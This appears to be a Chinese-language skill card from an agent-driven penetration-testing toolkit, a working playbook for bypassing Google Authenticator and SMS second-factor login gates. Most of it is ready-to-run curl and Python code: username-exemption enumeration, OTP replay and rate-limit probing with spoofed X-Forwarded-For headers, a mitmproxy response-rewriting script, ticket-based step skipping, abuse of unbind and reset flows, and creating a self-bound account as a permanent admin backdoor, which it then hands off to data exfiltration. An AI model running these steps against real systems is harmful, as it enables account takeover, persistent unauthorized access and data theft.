---
name: mfa-bypass
aliases: ["谷歌验证码怎么绕", "短信码过不去", "密码对了卡在验证码", "解除谷歌验证入口"]
description: >-
  第二因子闸的绕过工序。触发：登录要 6 位谷歌验证码/短信码、返回
  {"step":"google_verify"}、有备用码或「解除谷歌验证」入口、密码对了却进不去。
  产出：可进管理面的路径（豁免账号 / 响应篡改 / 步进跳过 / 自有绑定）+ 闸序结论。
group: auth
chain_stage: ② 认证面·第二因子
absorbed:
  - 2fa-bypass
  - admin-ga-gate-pentest
  - admin-console-mfa-gate-triage
version: 1.0.0
---

# 第二因子闸绕过

## 一、触发信号

- 登录表单有 `googleCode` / `otp` / `code` / `totp` / `mfaCode`，或第二步页面要 6 位数字。
- 登录响应是 `{"code":WARNING,"step":"google_verify","ticket":"..."}` / `{"mfa_required":true}`。
- 系统有「解除谷歌验证 / 重置 2FA / 备用码 / 恢复码」入口。
- 密码已确认正确（拿到 `403 权限不足` 或 `step=google_verify`），但过不了第二关。

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 用绕过路径（豁免账号 / 篡改响应 / 跳过步进 / 自有绑定）进到管理壳，且能调一条管理 API 改到数据 | 路径 + 请求 + 管理 API 回显 |
| `unverified` | 只拿到 `step=google_verify` 的 ticket，或绕过只到「页面跳转」没落到管理面 | ticket + 响应 + 缺的那一步 |
| `hint` | 闸序指纹、豁免候选、OTP 窗口/复用现象、备用码存在 | 指纹 + 对照结果 |
| `false-positive` | 空 code 的「请输入验证码」被当存在性判据；`success:false` 前端篡改后跳转但后端 401；自建账号的绑定流程被当绕过既有 2FA | 排除原因 + 后端响应 |

硬门槛：① 闸序必须用「**不存在用户名 + 非空假 code**」测，空 code 命中必填层，任何用户名都回同一句；② 改响应只改前端不算，判定看**后端**是否放行；③ 爆破前先测记账键，换来源后剩余次数仍递减 ⇒ 按账号记账 ⇒ 6 位空间不可达，当场判死。

## 三、命令

### 3.1 闸序指纹（零成本，先做这个）

```bash
T="https://<TARGET>"; U="$T/api/admin/login"; CT='Content-Type: application/json'
p(){ printf '%-42s ' "$1"; curl -sk -X POST "$U" -H "$CT" -d "$2" | head -c 150; echo; }
p "{}" '{}'
p "缺 code" '{"username":"zq7x9k2m4p","password":"x"}'
p "空 code" '{"username":"zq7x9k2m4p","password":"x","googleCode":""}'
p "假 code + 随机名" '{"username":"zq7x9k2m4p","password":"x","googleCode":"111111"}'
p "假 code + 已知名" '{"username":"admin","password":"x","googleCode":"111111"}'
```

| 回显 | 含义 |
|---|---|
| `请输入谷歌验证码` | 字段非空校验在最前，与账号无关，**不作**存在性判据 |
| `账号或密码错误` | 密码层；账号不存在 / 存在但未绑 MFA 都长这样 |
| `谷歌验证码错误` | **MFA 校验在密码之前**，且该用户名存在并已绑 TOTP（免费的存在性证据） |
| `该IP已被封禁` | 已进 IP 封禁层，后续判断全无效，先换出口 |

### 3.2 豁免用户名（最高性价比一步）

```bash
cat > /tmp/ga_oracle.py <<'PY'
import requests
URL="https://<TARGET>/api/admin/login"; H={"Content-Type":"application/json"}
NAMES=["root","admin","administrator","system","sysadmin","kefu","service",
       "test","master","manager","super","operator","demo","dev"]
for base in NAMES:
    for u in (base, base.capitalize(), base.upper(), base+" "):
        r=requests.post(URL,json={"username":u,"password":"Zz9!aa11","googleCode":""},headers=H,timeout=15)
        if "谷歌" in r.text and "错误" in r.text:      # 仍被 GA 挡住，跳过
            continue
        print("CAND",repr(u),r.status_code,r.text[:130])
PY
python3 /tmp/ga_oracle.py
```

判据：`code` 传**空串**跑（要看「有没有走 GA 分支」），任何**不是 GA 错误**的响应都是候选 —— `验证码为空`、`密码不正确`、锁定文案都算。豁免常写成 `if ($username !== 'root')` 严格比较，`Root`/`ROOT`/`rOot`/尾空格各自要试（尾空格多被 trim 回原名）。**不要试一两个名字就写「无豁免」**。

### 3.3 OTP 窗口与复用

```bash
python3 - <<'PY'
import requests, time
URL="https://<TARGET>/api/admin/login"; H={"Content-Type":"application/json"}
def shot(code, xff=None):
    h=dict(H); h.update({"X-Forwarded-For":xff} if xff else {})
    r=requests.post(URL,json={"username":"<KNOWN_USER>","password":"<KNOWN_PASS>","googleCode":code},
                    headers=h,timeout=15); return r.status_code, r.text[:110]
for i in range(3): print("replay", i, shot("000000")); time.sleep(0.3)     # 剩余次数是否递减
for i,ip in enumerate(["10.9.9.%d"%(i+1) for i in range(4)]):             # 换来源是否继续递减
    print("xff", ip, shot("000000", xff=ip)); time.sleep(0.3)
PY
```

① 递减 ⇒ 有计数窗口，读出每轮几次机会；② 换来源仍在减 ⇒ **按账号记账**，判死；③ 真拿到有效码后再登一次，看**同码 30 秒内能否复用**、上一码（`±1` 窗口）是否仍被接受 —— 复用成立才是 `confirmed` 级问题。

### 3.4 响应篡改与步进跳过

```bash
curl -sk -X POST "https://<TARGET>/api/login" -H 'Content-Type: application/json' \
  -d '{"username":"<KNOWN_USER>","password":"<KNOWN_PASS>"}' | python3 -m json.tool
cat > /tmp/replace.py <<'PY'
from mitmproxy import http
def response(flow):
    if "/api/login" in flow.request.pretty_url:
        t = flow.response.get_text()
        flow.response.set_text(t.replace('"mfa_required":true','"mfa_required":false')
                                 .replace('"success":false','"success":true')
                                 .replace('"step":"google_verify"','"step":"ok"'))
PY
mitmdump -p 8080 -s /tmp/replace.py
# 步进跳过：拿中间态 ticket 直接打落地接口
curl -sk -H 'X-MFA-Ticket: <TICKET>' -b /tmp/jar "https://<TARGET>/api/admin/current" -w '\n[%{http_code}]\n'
```

判据：篡改后前端跳进去、`GET /api/admin/current` 回 401 ⇒ 只改了前端，`false-positive`；后端回业务数据 ⇒ `confirmed`。

### 3.5 备用码与恢复流程

```bash
curl -sk -X POST "https://<TARGET>/api/mfa/verify" -H 'Content-Type: application/json' \
  -d '{"username":"<USER_A>","backup_code":"00000000"}'                 # 先数位数，再算空间
curl -sk -X POST "https://<TARGET>/api/user/forget" -H 'Content-Type: application/json' -d '{"username":"<USER_A>"}'
curl -sk -X POST "https://<TARGET>/api/user/ga/unbind" -H 'Content-Type: application/json' \
  -d '{"username":"<USER_A>","password":"<PASS_A>"}'                    # 解绑只要密码就通了
```

判据：找回密码走完后**登录不再要 OTP** ⇒ 2FA 被密码重置绕过（`confirmed`）；`ga/unbind` 只要密码就解绑 ⇒ 直接绕过。备用码多为 8 位以上，位数先数清；6 位且无限流才值得规划。

### 3.6 自己的账号走「绑定步」而不是「校验步」

面板对管理账号强制 GA 时，**你新建的账号是未绑定的**：第一次登录给的是 `google_bind`（把 secret 给出来扫），不是 `google_verify`。

```bash
curl -sk -X POST "https://<TARGET>/api/admin/login" -H 'Content-Type: application/json' \
  -d '{"username":"<SELF_USER>","password":"<SELF_PASS>"}' | python3 -m json.tool
curl -sk -b /tmp/jar "https://<TARGET>/google_bind" \
  | grep -oE 'data:image/[a-z]+;base64,[A-Za-z0-9+/=]+' | cut -d, -f2 | base64 -d > /tmp/qr.png
python3 -c "from pyzbar.pyzbar import decode; from PIL import Image; print(decode(Image.open('/tmp/qr.png'))[0].data.decode())"
python3 -c "import pyotp; print(pyotp.TOTP('ABCDEF...').now())"     # otpauth:// 里的 secret
```

之后：自己的口令 + 自己的 TOTP = 永久管理入口。不要去破解**既有管理员**的 TOTP（secret 在库里，循环依赖），造自己的绑定账号才是正路。绑定页若把 secret 回显成 `<COLLAB>` 上的二维码图片，同样解出来即可。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| GA 豁免账号 | 只缺口令与图形码 | `credential-attack` |
| 自己的绑定账号成了管理入口 | 建数据/导出/持久化 | `api-data-exfil` |
| 找回密码绕过了 2FA | 直接改密接管 | `password-reset-ato` |
| 中间态 ticket 能打管理 API | 当票用、看能否延寿 | `jwt-abuse` |
| OTP 按账号记账 + 6 位 | 判死，改打其它面 | `auth-oracle-enum` |
| 闸序 MFA 先于密码 | 密码爆破无意义 | 本卡 §3.2 |

## 五、常见假阴性

1. **用空 code 判闸序/枚举**：空串命中必填层，30 个用户名（含随机串）全同响。必须补非空假 code 轮。
2. **把 GA 错误当「账号不存在」**：`谷歌验证码错误` 对已绑定的存在账号与部分未知账号都会出现，不区分；只有**别的文案**才是信号。
3. **首试就锁就判「IP 被封」**：新出口第一次就锁，多半是账号本来就锁着；用同站非 admin 路径做对照。
4. **密码没解开就撞 GA**：闸序 GA 在前时，撞密码每发都白烧还会触发锁。
5. **响应篡改后前端跳转就当成功**：后端 401 = 没绕过，必须用后续管理 API 证明。
6. **备用码当 4 位去爆**：默认多为 8 位以上，位数先数清；同时测出口限流。
7. **只试 `admin` 一个豁免候选**：豁免常是 `root`/`kefu`/`operator` 或大小写变体，批量跑成本极低。

## 六、清理与留痕

- 自建绑定账号要落库（账号 + 口令 + TOTP secret + 绑定页 URL），交付时写清；不用就删，别留一堆管理账号。
- `/tmp/qr.png`、`/tmp/jar`、`/tmp/replace.py` 用完删除；`<VPS>` 上或本机的 mitmproxy 与 8080 监听一律关闭。
- 落地：`runs/mfa-<target>/gate.txt`（闸序五发原始响应）、`exempt.txt`、`otp-budget.txt`（剩余次数与记账键结论）。
- 报告只收 `confirmed`：路径 + 管理 API 回显；仅「前端跳进去了」的截图不进报告。
- 触发账号锁要写「哪个号、锁到几点」进交接，避免后续角色继续踩。

## 七、与相邻卡分工

- `auth-oracle-enum`：账号表、锁定阈值、记账键的测量在那边，本卡直接用结论。
- `credential-attack`：密码还没拿到时先回那边；拿到 `step=google_verify` 再回本卡。
- `password-reset-ato`：「重置流程不要 2FA」这条捷径在那卡执行。
- `jwt-abuse` / `session-token-lifecycle`：中间态 ticket 是 JWT 时的伪造与存活判定。
- `account-takeover-chain`：要接管的是**别人**而不是进管理面，走那条四刀链。
